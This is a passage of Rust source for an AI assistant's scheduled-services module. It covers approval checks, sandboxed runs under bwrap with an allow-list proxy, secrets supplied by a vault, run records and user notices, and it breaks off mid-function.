//! Clio's services (stage 3, S-69): programs that run by themselves on a schedule, with no model
//! in the loop. Written and run only here, in the person's own `clio` process: never from the
//! jail, never by the tool host. `<data>/services` holds them the way `<data>/skills` holds the
//! skills (`skills.rs`, `Kind::Service`: the same lock, versions, records and `removed/`):
//!
//! - `versions/<name>/<n>/`: `service.json` and its files, as approved, byte for byte.
//! - `records/<name>.json`: on or off (and why: paused), current version, failures in a row.
//! - `state/<name>/` (0700): the only folder of Clio's a run may write, its `$CLIO_STATE_DIR`.
//! - `runs/<name>.json`: its last 50 runs; `notices.json`: what the person is told when a chat
//!   opens (a pause, an `attention` run), and `/services` shows.
//! - `locks/<name>.lock`: held while it runs; a run due meanwhile is skipped.
//!   `locks/agent.lock`: held while an agent service runs (one at a time); `agent-notices.json`:
//!   one notice per agent service's run, given to the chat's model too.
//!
//! A run: the version's files must still be what was approved (else it pauses), its secrets come
//! from the vault only when the vault lets each go to every one of its hosts (else it waits, and
//! is tried again at most every 15 minutes), and the host launcher runs it under bwrap as the
//! person: the machine read-only, nothing of the home but its version folder, the paths it
//! declared to read (read-only) and to write, its state folder; `/run` hidden; no new privileges;
//! its limits (a transient user scope's cgroup when one starts, else per process); `umask 077`;
//! and the network only through an allow-list proxy of its hosts that connects only to public
//! addresses.

use std::fs;
use std::io::Read;
use std::os::unix::fs::OpenOptionsExt;
use std::path::{Path, PathBuf};
use std::time::Duration;

use clio_brain::pi::sessions::list_sessions;
use clio_node::{HostJail, HostJob, ServiceRun};
use clio_toolhost::services::{self as sv, Manifest, Run};
use clio_toolhost::skills::SkillFile;
use clio_vault::{Scrubber, VaultClient, VaultError};
use serde::{Deserialize, Serialize};

use super::home::Dirs;
use super::skills::{self, Kind, Record};
use super::{Res, io_err, mkdir_private, now_ms, write_private};

/// Why a service is off when Clio turned it off.
pub const PAUSED_FAILS: &str = "paused: three failed runs in a row";
pub const PAUSED_CHANGED: &str = "paused: its files changed on disk after it was approved";
/// Notices kept.
const KEPT_NOTICES: usize = 50;
/// `<services>/locks/agent.lock`: held while an agent service runs. One at a time on the machine
/// (cost, the judge's load): another due meanwhile is skipped, and the next minute tries again.
pub const AGENT_LOCK: &str = "agent.lock";
/// `state/<name>/agent-started` (its start and who started it): written before an agent
/// service's session, removed once its run is recorded. Found while its lock is held, that run
/// was stopped from outside (its scope's `RuntimeMaxSec`) and recorded nothing.
const AGENT_STARTED: &str = "agent-started";
pub const STOPPED_OUTSIDE: &str = "stopped from outside past its time";
/// Why no agent service runs without scopes.
pub(crate) fn no_scope() -> String {
    format!(
        "{}, so an agent service cannot run in a scope of its own, stopped from outside past its time",
        super::outside::MISSING
    )
}
/// A service waiting for the vault or a secret is tried again by the timer at most this often.
pub const WAIT_RETRY_MS: i64 = 15 * 60_000;

pub fn root(d: &Dirs) -> PathBuf {
    d.data.join("services")
}

/// `<data>/services/timer-off`: the person turned the timer off (`clio services disable`). While
/// it is there nothing sets the timer up by itself; `clio services enable` removes it. Written
/// only by the person's own `clio`, in Clio's data (no tool or jailed process reaches it).
const KEPT_OFF: &str = "timer-off";

pub(crate) fn timer_kept_off(d: &Dirs) -> bool {
    root(d).join(KEPT_OFF).exists()
}

fn state_dir(root: &Path, name: &str) -> PathBuf {
    root.join("state").join(name)
}

// ---- notices --------------------------------------------------------------------------------

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Notice {
    pub at_ms: i64,
    pub name: String,
    pub text: String,
    /// Shown when a chat opened.
    #[serde(default)]
    pub seen: bool,
}

pub(crate) fn with_notices<T>(root: &Path, f: impl FnOnce(&mut Vec<Notice>) -> T) -> Res<T> {
    with_notices_in(root, "notices.json", f)
}

/// `with_notices` of another file of `root` (`agent-notices.json`), under the same lock.
pub(crate) fn with_notices_in<T>(
    root: &Path,
    file: &str,
    f: impl FnOnce(&mut Vec<Notice>) -> T,
) -> Res<T> {
    mkdir_private(root)?;
    let lock = root.join(".notices.lock");
    let l = fs::OpenOptions::new()
        .create(true)
        .truncate(false)
        .write(true)
        .mode(0o600)
        .open(&lock)
        .map_err(|e| io_err(&lock, &e))?;
    rustix::fs::flock(&l, rustix::fs::FlockOperation::LockExclusive)
        .map_err(|e| format!("{}: {e}", lock.display()))?;
    let p = root.join(file);
    let mut all: Vec<Notice> = fs::read_to_string(&p)
        .ok()
        .and_then(|t| serde_json::from_str(&t).ok())
        .unwrap_or_default();
    let out = f(&mut all);
    let keep = all.len().saturating_sub(KEPT_NOTICES);
    all.drain(..keep);
    let tmp = p.with_extension("json.tmp");
    write_private(
        &tmp,
        &serde_json::to_vec_pretty(&all).map_err(|e| e.to_string())?,
    )?;
    fs::rename(&tmp, &p).map_err(|e| io_err(&p, &e))?;
    Ok(out)
}

pub(crate) fn notice(root: &Path, name: &str, text: &str) {
    notice_told(root, name, text, false);
}

fn notice_told(root: &Path, name: &str, text: &str, seen: bool) {
    let n = Notice {
        at_ms: now_ms(),
        name: name.into(),
        text: text.into(),
        seen,
    };
    if let Err(e) = with_notices(root, |all| all.push(n)) {
        eprintln!("clio services: a notice was lost: {e}");
    }
}

/// `notice` of an alert (the service is paused, or asks for attention): a person who writes from
/// the page, in the channel last used, is told there (`shown`; `None`: it was already) and not in
/// the terminal's next chat.
fn alert(d: &Dirs, name: &str, text: &str, shown: Option<&str>) {
    let key = list_sessions(&super::pi::paths(d).sessions_dir())
        .sessions
        .iter()
        .filter_map(|s| super::channels::of_run(d, &s.id))
        .find(|(k, _)| !super::channels::is_hidden(d, k))
        .map_or_else(|| clio_toolhost::channels::MAIN.into(), |(k, _)| k);
    let seen = super::away::told_on_page(d, &key, shown);
    notice_told(&root(d), name, text, seen);
}

/// `notice`, unless the same one was given already (seen or not).
pub(crate) fn notice_once(root: &Path, name: &str, text: &str) {
    let n = Notice {
        at_ms: now_ms(),
        name: name.into(),
        text: text.into(),
        seen: false,
    };
    let r = with_notices(root, |all| {
        if !all.iter().any(|o| o.name == n.name && o.text == n.text) {
            all.push(n);
        }
    });
    if let Err(e) = r {
        eprintln!("clio services: a notice was lost: {e}");
    }
}

fn notice_line(n: &Notice, word: &str) -> String {
    super::tui::sanitize::line(&format!("{word} «{}»: {}", n.name, n.text))
}

/// The notices no chat has shown yet, as quiet notes, now marked seen.
pub fn take_notices(d: &Dirs) -> Vec<String> {
    take_notices_in(&root(d), "service")
}

/// `take_notices` of a folder whose notices are about a `word` (`service`, `MCP server`).
pub(crate) fn take_notices_in(root: &Path, word: &str) -> Vec<String> {
    take_from(root, "notices.json", |n| notice_line(n, word))
}

/// The notices of `root`'s `file` not shown yet, each as `line` says, now marked seen.
pub(crate) fn take_from(root: &Path, file: &str, line: impl Fn(&Notice) -> String) -> Vec<String> {
    if !root.join(file).is_file() {
        return vec![];
    }
    with_notices_in(root, file, |all| {
        all.iter_mut()
            .filter(|n| !n.seen)
            .map(|n| {
                n.seen = true;
                line(n)
            })
            .collect()
    })
    .unwrap_or_default()
}

pub(crate) fn recent_notices(root: &Path, k: usize) -> Vec<Notice> {
    let all: Vec<Notice> = fs::read_to_string(root.join("notices.json"))
        .ok()
        .and_then(|t| serde_json::from_str(&t).ok())
        .unwrap_or_default();
    all.into_iter().rev().take(k).collect()
}

// ---- registering ----------------------------------------------------------------------------

/// Registers service `p` exactly as it was set aside and shown (the person approved it): its
/// manifest and files must still be what was reviewed (`sha256`), its manifest Clio's own, and
/// its write paths allowed under this home. Only `clio approve` / the Approval box get here.
pub fn register_approved(d: &Dirs, p: &clio_toolhost::pending::Pending) -> Res<String> {
    let (m, mut files) = approved_manifest(d, p)?;
    let (name, description, manifest, _) = clio_toolhost::pending::service_of(p)
        .ok_or_else(|| format!("{} is not a service", p.id))?;
    let root = root(d);
    // An agent service is kept only after a trial that ran (its run's id, a trial on record that
    // ran this very manifest), or with none while its scope is still the registered version's.
    let trial = clio_toolhost::pending::trial_of(p);
    if sv::is_agent(&m)
        && trial != Some("unchanged")
        && !trial.is_some_and(|t| super::agent_service::tried(&root, t, &m))
    {
        return Err(format!(
            "{}: an agent service is kept only after its trial ran: nothing was registered",
            p.id
        ));
    }
    if clio_toolhost::pending::trial_of(p) == Some("unchanged")
        && !super::agent_service::unchanged(&root, &m)
    {
        return Err(format!(
            "{}: its instruction or scope is no longer the registered version's: nothing was registered",
            p.id
        ));
    }
    // Stored in path order: what a run reads back from the folder is hashed the same way.
    files.sort_by(|a, b| a.path.cmp(&b.path));
    let verdict = match (
        clio_toolhost::pending::trial_of(p),
        p.args["verdict"].as_str(),
    ) {
        (Some("unchanged"), _) => "unchanged scope, approved",
        (Some(_), _) => "tried, approved",
        (None, Some("passes")) => "passes, approved",
        _ => "not checked, approved",
    };
    let n = skills::register_in(
        &root,
        Kind::Service,
        &skills::New {
            name,
            description,
            skill_md: manifest,
            files: &files,
            by: "person",
            verdict,
        },
    )?;
    mkdir_private(&state_dir(&root, name))?;
    let timer = if super::timer::files_exist(&d.home) {
        String::new()
    } else {
        format!(" ({})", timer_off_words(d))
    };
    Ok(format!(
        "the service «{name}» is registered (version {n}): it runs {}{timer}",
        when_words(&m)
    ))
}

/// Service item `p` as it was set aside and shown: its manifest and files still what was reviewed
/// (`sha256`), its manifest Clio's own, and its write and read paths allowed under this home (an
/// agent's write folder may not be there yet: `agent_write_refused`).
pub(crate) fn approved_manifest(
    d: &Dirs,
    p: &clio_toolhost::pending::Pending,
) -> Res<(Manifest, Vec<SkillFile>)> {
    let (name, _, manifest, files) = clio_toolhost::pending::service_of(p)
        .ok_or_else(|| format!("{} is not a service", p.id))?;
    let files: Vec<SkillFile> = files
        .into_iter()
        .map(|(path, content)| SkillFile {
            path: path.into(),
            content: content.into(),
        })
        .collect();
    if p.args["sha256"].as_str() != Some(&clio_toolhost::skills::digest(manifest, &files)) {
        return Err(format!(
            "{} is not what was reviewed: nothing was registered",
            p.id
        ));
    }
    let m = sv::check_stored(name, manifest, &files)?;
    let write_refused = if sv::is_agent(&m) {
        sv::agent_write_refused
    } else {
        sv::write_refused
    };
    if let Some(why) = m
        .writes
        .iter()
        .find_map(|w| write_refused(w, &d.home, &d.closed()))
    {
        return Err(format!("writes: {why}: nothing was registered"));
    }
    if let Some(why) = m
        .reads
        .iter()
        .find_map(|r| sv::read_refused(r, &d.home, &d.closed()))
    {
        return Err(format!("reads: {why}: nothing was registered"));
    }
    Ok((m, files))
}

fn when_words(m: &Manifest) -> String {
    match &m.schedule.at {
        Some(at) => format!("every day at {at}"),
        None => format!("every {}", m.schedule.every),
    }
}

// ---- running --------------------------------------------------------------------------------

/// Every file under `dir`, read without following a link (a link, or anything not a plain file
/// or folder, is an error): the main file and the rest, in path order.
fn read_tree(dir: &Path, main: &str) -> Res<(String, Vec<SkillFile>)> {
    fn walk(base: &Path, rel: &str, out: &mut Vec<SkillFile>) -> Res<()> {
        let at = if rel.is_empty() {
            base.to_path_buf()
        } else {
            base.join(rel)
        };
        for e in fs::read_dir(&at).map_err(|e| io_err(&at, &e))? {
            let e = e.map_err(|e| io_err(&at, &e))?;
            let name = e.file_name().to_string_lossy().into_owned();
            let r = if rel.is_empty() {
                name
            } else {
                format!("{rel}/{name}")
            };
            let p = base.join(&r);
            let meta = fs::symlink_metadata(&p).map_err(|e| io_err(&p, &e))?;
            if meta.is_dir() {
                walk(base, &r, out)?;
            } else if meta.is_file() {
                let mut t = String::new();
                fs::OpenOptions::new()
                    .read(true)
                    .custom_flags(rustix::fs::OFlags::NOFOLLOW.bits() as i32)
                    .open(&p)
                    .and_then(|mut f| f.read_to_string(&mut t))
                    .map_err(|e| io_err(&p, &e))?;
                out.push(SkillFile {
                    path: r,
                    content: t,
                });
            } else {
                return Err(format!("{}: not a plain file", p.display()));
            }
        }
        Ok(())
    }
    let mut all = vec![];
    walk(dir, "", &mut all)?;
    let i = all
        .iter()
        .position(|f| f.path == main)
        .ok_or_else(|| format!("{main} is missing"))?;
    let m = all.remove(i);
    all.sort_by(|a, b| a.path.cmp(&b.path));
    Ok((m.content, all))
}

/// The registered version of `r`, as approved: `Err` when anything in its folder changed.
fn verified(root: &Path, r: &Record) -> Res<Manifest> {
    let v = r
        .versions
        .iter()
        .find(|v| v.n == r.current)
        .ok_or("its current version is not in its record")?;
    let (main, files) = read_tree(&skills::version_dir(root, &r.name, r.current), sv::MANIFEST)?;
    if clio_toolhost::skills::digest(&main, &files) != v.sha256 {
        return Err("its files are not what was approved".into());
    }
    sv::check_stored(&r.name, &main, &files)
}

fn save_run(root: &Path, name: &str, run: Run) -> Res<()> {
    let dir = root.join("runs");
    mkdir_private(&dir)?;
    let mut all = sv::runs(root, name);
    // Waiting again for the same thing: one entry, its time moved on.
    match all.last_mut() {
        Some(l) if l.outcome == "waiting" && run.outcome == "waiting" && l.why == run.why => {
            *l = run;
        }
        _ => all.push(run),
    }
    let keep = all.len().saturating_sub(sv::KEPT_RUNS);
    all.drain(..keep);
    let p = dir.join(format!("{name}.json"));
    let tmp = p.with_extension("json.tmp");
    write_private(
        &tmp,
        &serde_json::to_vec_pretty(&all).map_err(|e| e.to_string())?,
    )?;
    fs::rename(&tmp, &p).map_err(|e| io_err(&p, &e))
}

/// Changes the record of `name` under the folder's lock (a run and `clio services` may race).
fn update_record(root: &Path, name: &str, f: impl FnOnce(&mut Record)) -> Res<()> {
    let _l = skills::lock_in(root, Kind::Service)?;
    let mut r =
        skills::record(root, name).ok_or_else(|| format!("there is no service «{name}»"))?;
    f(&mut r);
    skills::save(root, &r)
}

/// Service `name`'s files are not what was approved: it is paused and the person told.
fn pause_changed(d: &Dirs, name: &str) {
    let why = PAUSED_CHANGED;
    let done = update_record(&root(d), name, |r| {
        r.enabled = false;
        r.off = Some(why.into());
    });
    if let Err(e) = done {
        eprintln!("clio services: «{name}» could not be paused: {e}");
    }
    alert(
        d,
        name,
        &format!("{why}; clio services on {name} turns it back on"),
        Some(&crate::tr!(
            "el servicio «{}» se pausó: sus archivos cambiaron después de que lo aprobaste",
            "service «{}» was paused: its files changed after you approved it",
            name
        )),
    );
}

/// `'…'` for bash, whatever `s` holds.
pub(crate) fn quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', r"'\''"))
}

/// What a run needs from outside this module: the launcher, the `clio` binary (the forwarder
/// inside the jail is `clio pi-net`), the vault's gateway socket, and the folder for the proxy.
pub struct Runner<'a> {
    pub dirs: &'a Dirs,
    pub jail: &'a HostJail,
    pub exe: PathBuf,
    pub gateway: Option<PathBuf>,
    pub proxy_parent: PathBuf,
}

impl<'a> Runner<'a> {
    pub fn new(dirs: &'a Dirs, jail: &'a HostJail) -> Res<Self> {
        let rt = dirs.need_runtime()?.to_path_buf();
        mkdir_private(&rt)?;
        Ok(Self {
            dirs,
            jail,
            exe: std::env::current_exe().map_err(|e| e.to_string())?,
            gateway: super::vault::gateway_socket(dirs).ok(),
            proxy_parent: rt,
        })
    }

    /// Runs `name` now (`by`: `timer` or `person`): `Ok(None)` when it was skipped because a run
    /// of it is still going. Every other end is a recorded run.
    pub fn run(&self, name: &str, by: &str) -> Res<Option<Run>> {
        self.run_checked(name, by, None)
    }

    /// `run`; with `due_at`, only if it is still due then once its lock is taken (`due_now`):
    /// a run started meanwhile, or a wait less than 15 minutes ago, makes it `Ok(None)`.
    pub fn run_checked(&self, name: &str, by: &str, due_at: Option<i64>) -> Res<Option<Run>> {
        let root = root(self.dirs);
        let r =
            skills::record(&root, name).ok_or_else(|| format!("there is no service «{name}»"))?;
        if !r.enabled {
            return Err(format!(
                "«{name}» is off ({}): clio services on {name}",
                r.off.as_deref().unwrap_or("off")
            ));
        }
        let lock = lock_file(&root, &format!("{name}.lock"))?;
        if !crate::cli::lock_soon(&lock) {
            return Ok(None);
        }
        if let Some(stopped) = self.stopped_outside(&root, &r)?
            && !skills::record(&root, name).is_some_and(|r| r.enabled)
        {
            return Ok(Some(stopped));
        }
        if let Some(now) = due_at
            && !due_now(&root, name, now)?
        {
            return Ok(None);
        }
        let prev = sv::runs(&root, name).last().cloned();
        let start = now_ms();
        let began = std::time::Instant::now();
        let mut run = Run {
            start_ms: start,
            ms: 0,
            version: r.current,
            outcome: "failed".into(),
            exit: None,
            why: String::new(),
            tail: String::new(),
            by: by.into(),
            ..Run::default()
        };
        let m = match verified(&root, &r) {
            Ok(m) => m,
            Err(e) => {
                run.outcome = "paused".into();
                run.why = "its files changed after approval".into();
                save_run(&root, name, run.clone())?;
                pause_changed(self.dirs, name);
                self.log(name, &run, false);
                eprintln!("clio services: «{name}»: {e}");
                return Ok(Some(run));
            }
        };
        if sv::is_agent(&m) {
            let agent = lock_file(&root, AGENT_LOCK)?;
            if !crate::cli::lock_soon(&agent) {
                return Ok(None);
            }
            // Its folders as approved may have changed since: checked again before any session,
            // each there (its trial's yes made it; one gone since is never made again).
            let control = self.dirs.closed();
            if let Some(why) = m
                .writes
                .iter()
                .find_map(|w| sv::write_refused(w, &self.dirs.home, &control))
            {
                run.why = format!("writes: {why}");
            } else {
                let state = state_dir(&root, name);
                mkdir_private(&state)?;
                write_private(
                    &state.join(AGENT_STARTED),
                    format!("{start}\n{by}").as_bytes(),
                )?;
                run = super::agent_service::run_once(self.dirs, name, &m, by).unwrap_or_else(|e| {
                    run.why = e;
                    run
                });
            }
            run.ms = u64::try_from(began.elapsed().as_millis()).unwrap_or(u64::MAX);
            return self.finish(&root, name, run, prev.as_ref(), &m);
        }
        let outcome = self.launch(&root, &r, &m, &mut run);
        run.ms = u64::try_from(began.elapsed().as_millis()).unwrap_or(u64::MAX);
        if let Err(why) = outcome {
            run.outcome = "failed".into();
            run.why = why;
        }
        self.finish(&root, name, run, prev.as_ref(), &m)
    }

    /// What follows every run that started: its record, `after`, its line in the action log.
    fn finish(
        &self,
        root: &Path,
        name: &str,
        run: Run,
        prev: Option<&Run>,
        m: &Manifest,
    ) -> Res<Option<Run>> {
        save_run(root, name, run.clone())?;
        let _ = fs::remove_file(state_dir(root, name).join(AGENT_STARTED));
        self.after(root, name, &run, prev, m);
        // An agent's run reaches the web through its tools.
        self.log(name, &run, !m.network.is_empty() || sv::is_agent(m));
        Ok(Some(run))
    }

    /// The run of `r` that left its `AGENT_STARTED` and never ended (we hold its lock), recorded
    /// now as failed: it counts toward the pause and is one notice.
    fn stopped_outside(&self, root: &Path, r: &Record) -> Res<Option<Run>> {
        let marker = state_dir(root, &r.name).join(AGENT_STARTED);
        let Ok(text) = fs::read_to_string(&marker) else {
            return Ok(None);
        };
        let m = match verified(root, r) {
            Ok(m) if sv::is_agent(&m) => m,
            // Its files changed (the run that follows pauses it), or a service with a command,
            // which may write its own state folder: the marker means nothing.
            _ => {
                let _ = fs::remove_file(&marker);
                return Ok(None);
            }
        };
        let (start, by) = text.split_once('\n').unwrap_or((&text, "timer"));
        let run = Run {
            start_ms: start.trim().parse().unwrap_or(0),
            version: r.current,
            outcome: "failed".into(),
            why: STOPPED_OUTSIDE.into(),
            by: by.trim().into(),
            ..Run::default()
        };
        let prev = sv::runs(root, &r.name).last().cloned();
        self.finish(root, &r.name, run, prev.as_ref(), &m)
    }

    /// The failures in a row, the pause after the third, the notice of an `attention`, and of a
    /// wait once (not again while it waits for the same thing). An agent service's run that
    /// ended is one notice of its own (`agent_service::notice`), whatever it ended as.
    fn after(&self, root: &Path, name: &str, run: &Run, prev: Option<&Run>, m: &Manifest) {
        let mut paused = false;
        let counted = update_record(root, name, |r| match run.outcome.as_str() {
            "ok" | "attention" => r.failures = 0,
            "failed" => {
                r.failures += 1;
                if r.failures >= sv::FAILS_TO_PAUSE && r.enabled {
                    r.enabled = false;
                    r.off = Some(PAUSED_FAILS.into());
                    paused = true;
                }
            }
            _ => {}
        });
        if let Err(e) = counted {
            eprintln!("clio services: «{name}»: {e}");
        }
        if paused {
            alert(
                self.dirs,
                name,
                &format!("{PAUSED_FAILS}; clio services logs {name} shows why"),
                Some(&crate::tr!(
                    "el servicio «{}» se pausó: falló tres veces seguidas",
                    "service «{}» was paused: three failed runs in a row",
                    name
                )),
            );
        }
        if run.outcome == "waiting"
            && !prev.is_some_and(|p| p.outcome == "waiting" && p.why == run.why)
        {
            notice(
                root,
                name,
                &format!(
                    "{}; it is tried again every {} minutes",
                    run.why,
                    WAIT_RETRY_MS / 60_000
                ),
            );
        }
        if sv::is_agent(m) {
            if matches!(run.outcome.as_str(), "ok" | "attention" | "failed") {
                super::agent_service::notice(root, name, run, &m.writes);
            }
        } else if run.outcome == "attention" {
            // Its last lines: a service prints why last.
            let mut first: Vec<&str> = run
                .tail
                .lines()
                .rev()
                .filter(|l| !l.trim().is_empty())
                .take(3)
                .collect();
            first.reverse();
            let said = if first.is_empty() {
                "(it printed nothing)".into()
            } else {
                first.join(" / ")
            };
            let shown = crate::tr!(
                "«{}» pide tu atención: {}",
                "«{}» needs your attention: {}",
                name,
                said
            );
            // One that goes on asking, run after run, goes to the page (and the phone) once.
            let again = prev.is_some_and(|p| p.outcome == "attention");
            alert(
                self.dirs,
                name,
                &format!("needs your attention: {said}"),
                (!again).then_some(&shown),
            );
        }
    }

    /// One line of the action log per run: the name and the outcome, never what it printed.
    fn log(&self, name: &str, run: &Run, network: bool) {
        if let Err(e) = clio_toolhost::host::log_line(
            &super::pending::state(self.dirs),
            "services",
            &format!("service:{name}"),
            "service_run",
            name,
            network,
            &run.outcome,
            "services/run",
            run.exit.map(i64::from),
        ) {
            eprintln!("clio services: the action log lost a line: {e}");
        }
    }

    /// Secrets, the proxy, the launcher: fills `run`; `Err` is a failure and why.
    fn launch(&self, root: &Path, r: &Record, m: &Manifest, run: &mut Run) -> Res<()> {
        let state = state_dir(root, &r.name);
        mkdir_private(&state)?;
        let vdir = skills::version_dir(root, &r.name, r.current);
        let spec = Spec {
            tool: "service",
            name: &r.name,
            command: &m.command,
            stdin: false,
            cwd: vdir.clone(),
            home: self.dirs.home.clone(),
            network: &m.network,
            secrets: &m.secrets,
            export_secrets: true,
            reads: &m.reads,
            writes: &m.writes,
            own: vec![state.clone()],
            shows: vec![vdir],
            env: vec![("CLIO_SERVICE".to_owned(), r.name.clone())],
            cpu_percent: m.limits.cpu_percent,
            memory_mb: m.limits.memory_mb,
            seconds: m.limits.seconds,
        };
        let (job, input, scrub, proxy) = match self.prepare(&spec)? {
            Prepared::Wait(why) => {
                run.outcome = "waiting".into();
                run.why = why;
                return Ok(());
            }
            Prepared::Ready {
                job,
                input,
                scrub,
                proxy,
            } => (job, input, scrub, proxy),
        };
        let out = self.jail.run_service(&job, input, &|| false);
        drop(proxy);
        let (out, scoped) = out?;
        run.limits = if scoped { "cgroup" } else { "per-process" }.into();
        let both = format!("{}{}", out.stdout, out.stderr);
        // Its own secrets by value, then the vault's (every secret it holds); a vault that cannot
        // filter means the output is not kept.
        let mut text = scrub.scrub(&both);
        if let Some(g) = &self.gateway
            && g.exists()
        {
            match VaultClient::new(g).scrub(&text) {
                Ok(t) => text = t,
                Err(VaultError::Io(_)) if m.secrets.is_empty() => {}
                Err(_) => text = "(output withheld: the vault could not filter it)".into(),
            }
        }
        let text = super::tui::sanitize::multiline(&text);
        let cut = text.len().saturating_sub(sv::TAIL_BYTES);
        let cut = (cut..=text.len())
            .find(|i| text.is_char_boundary(*i))
            .unwrap_or(text.len());
        run.tail = text[cut..].trim().to_owned();
        run.exit = out.exit_code;
        (run.outcome, run.why) = if out.timed_out {
            (
                "failed".into(),
                format!("over its time limit of {} s", m.limits.seconds),
            )
        } else {
            match out.exit_code {
                Some(0) => ("ok".into(), String::new()),
                Some(sv::ATTENTION) => ("attention".into(), String::new()),
                Some(_) => ("failed".into(), String::new()),
                None => (
                    "failed".into(),
                    format!("ended by signal {}", out.signal.unwrap_or(0)),
                ),
            }
        };
        Ok(())
    }
}

/// What a program in a service's jail declared (a service's run, an MCP server, npm for one):
/// the same checks, secrets, proxy and launcher for all (S-69, S-70).
pub struct Spec<'s> {
    /// The vault's tool its secrets are bound to: `service` or `mcp` (`<tool>:<host>`).
    pub tool: &'s str,
    pub name: &'s str,
    /// Run by `bash -c` after the secrets are read into their variables.
    pub command: &'s str,
    /// Its standard input stays open after the secrets (an MCP server talks over it); else
    /// `/dev/null`.
    pub stdin: bool,
    pub cwd: PathBuf,
    /// Its `HOME` (a service: the person's, hidden; an MCP server: its own folder).
    pub home: PathBuf,
    pub network: &'s [String],
    pub secrets: &'s [sv::SecretUse],
    /// Its secrets read into their variables (every program but Clio's bridge). `false`: they
    /// stay on its standard input only, raw and NUL-terminated (`Prepared::Ready.input`), for a
    /// program that reads them itself; never a variable.
    pub export_secrets: bool,
    pub reads: &'s [String],
    pub writes: &'s [String],
    /// Clio's folders it may write (the first is `$CLIO_STATE_DIR`): private, existing.
    pub own: Vec<PathBuf>,
    /// Clio's folders (or the home's) it may read.
    pub shows: Vec<PathBuf>,
    pub env: Vec<(String, String)>,
    pub cpu_percent: u32,
    pub memory_mb: u64,
    /// A service's time limit; a long-lived program's processor-time budget.
    pub seconds: u64,
}

/// A program ready to start, or why it waits (the vault, a secret not allowed to a host).
// One lives for a moment before a start: boxing the large variant would buy nothing.
#[allow(clippy::large_enum_variant)]
pub enum Prepared {
    Wait(String),
    Ready {
        job: ServiceRun,
        /// Its secrets, NUL-terminated, for its standard input.
        input: Vec<u8>,
        /// Its secrets' values.
        scrub: Scrubber,
        /// Its hosts' proxy: alive as long as the program.
        proxy: Option<clio_brain::pi::net::EgressProxy>,
    },
}

impl Runner<'_> {
    /// The paths checked again (what is there now, not what was there at approval), the secrets
    /// from the vault only when it lets each go to every declared host (the program can send it
    /// to any of them), only as their variable; the proxy of its hosts; the masks.
    pub fn prepare(&self, s: &Spec<'_>) -> Res<Prepared> {
        if self.jail.launcher() == clio_node::Launcher::Systemd {
            return Err(NOT_SYSTEMD.into());
        }
        let d = self.dirs;
        let control = d.closed();
        let mut writable = s.own.clone();
        for w in s.writes {
            if let Some(why) = sv::write_refused(w, &d.home, &control) {
                return Err(format!("writes: {why}"));
            }
            writable.push(PathBuf::from(w));
        }
        let mut shows = s.shows.clone();
        let mcp = s.tool == "mcp";
        let root = super::mcp_servers::root(d);
        for p in s.reads {
            let refused = if mcp {
                clio_toolhost::mcp::read_refused(p, &d.home, &control, &root)
            } else {
                sv::read_refused(p, &d.home, &control)
            };
            if let Some(why) = refused {
                return Err(format!("reads: {why}"));
            }
            shows.push(PathBuf::from(p));
        }
        // Any public site only for an MCP server that holds nothing to take there.
        if s.network.iter().any(|h| h == clio_toolhost::mcp::ANY_HOST)
            && let Some(why) =
                clio_toolhost::mcp::any_host_refused(s.network, s.secrets, s.reads, s.writes, &root)
                    .or_else(|| (!mcp).then(|| "only an MCP server may reach any site".into()))
        {
            return Err(format!("network: {why}"));
        }
        // The forwarder (`clio pi-net`) runs inside: the binary is shown when a mask hides it.
        shows.push(self.exe.clone());
        let scrub = Scrubber::default();
        let mut input = Vec::new();
        let mut prefix = String::new();
        // A remote MCP server's key and tokens go raw on the bridge's input, never in a variable
        // of anyone's program, whatever its manifest says.
        if let Some(sec) = s
            .secrets
            .iter()
            .find(|sec| s.export_secrets && sec.name.starts_with(sv::MCP_OWN))
        {
            return Err(format!(
                "the secret {} is an MCP server's key or token: it is never given to a program as a variable",
                sec.name
            ));
        }
        if !s.secrets.is_empty() {
            let Some(g) = &self.gateway else {
                return Ok(Prepared::Wait(
                    "waiting for the vault (it is not running)".into(),
                ));
            };
            let vault = VaultClient::new(g);
            let trace = format!("{}:{}", s.tool, s.name);
            let wait = |e: &VaultError, name: &str, host: &str| match e {
                VaultError::Locked => "waiting for the vault (it is locked)".to_owned(),
                VaultError::Io(_) => "waiting for the vault (it is not running)".into(),
                _ => format!(
                    "waiting for the secret {name} to be allowed to reach {host} (a secret bound to {}:{host} is needed)",
                    s.tool
                ),
            };
            for sec in s.secrets {
                if !s.network.iter().any(|h| sv::host_of(h) == sec.host) {
                    return Err(format!("the secret {} is for an undeclared host", sec.name));
                }
                for h in s.network {
                    if let Err(e) = vault.check(&sec.name, s.tool, Some(sv::host_of(h)), &trace) {
                        return Ok(Prepared::Wait(wait(&e, &sec.name, sv::host_of(h))));
                    }
                }
            }
            for sec in s.secrets {
                match vault.resolve(&sec.name, s.tool, &sec.host, &trace) {
                    Ok(v) => {
                        scrub.add(&sec.name, v.expose());
                        input.extend_from_slice(v.expose().as_bytes());
                        input.push(0);
                        if s.export_secrets {
                            prefix.push_str(&format!(
                                "IFS= read -r -d '' {e} || exit 75; export {e}; ",
                                e = sec.env
                            ));
                        }
                    }
                    Err(e) => {
                        input.fill(0);
                        return Ok(Prepared::Wait(wait(&e, &sec.name, &sec.host)));
                    }
                }
            }
        }
        // What it writes is its own: private, as everything of Clio's (S-23).
        let mut prefix = format!("umask 077; {prefix}");
        if !s.stdin {
            prefix.push_str("exec </dev/null; ");
        }
        let mut env = vec![(
            "CLIO_STATE_DIR".to_owned(),
            writable
                .first()
                .map(|w| w.display().to_string())
                .unwrap_or_default(),
        )];
        env.extend(s.env.iter().cloned());
        let mut command = format!("{prefix}{}", s.command);
        let mut egress = None;
        let proxy = if s.network.is_empty() {
            None
        } else {
            let allow: Vec<String> = s
                .network
                .iter()
                .filter_map(|h| {
                    if h == clio_toolhost::mcp::ANY_HOST {
                        Some(h.clone())
                    } else {
                        sv::host_port(h)
                    }
                })
                .collect();
            let mut p =
                clio_brain::pi::net::EgressProxy::start_service(&self.proxy_parent, &allow)?;
            shows.push(p.dir().to_path_buf());
            let forward = clio_brain::pi::jail::forward_addr(&mut p)?;
            let port = forward
                .parse::<std::net::SocketAddr>()
                .map_err(|e| format!("{forward}: {e}"))?
                .port();
            egress = Some((port, p.socket().to_path_buf()));
            // npm's own too: it is what an MCP server's install runs.
            for k in [
                "HTTPS_PROXY",
                "HTTP_PROXY",
                "https_proxy",
                "http_proxy",
                "npm_config_https_proxy",
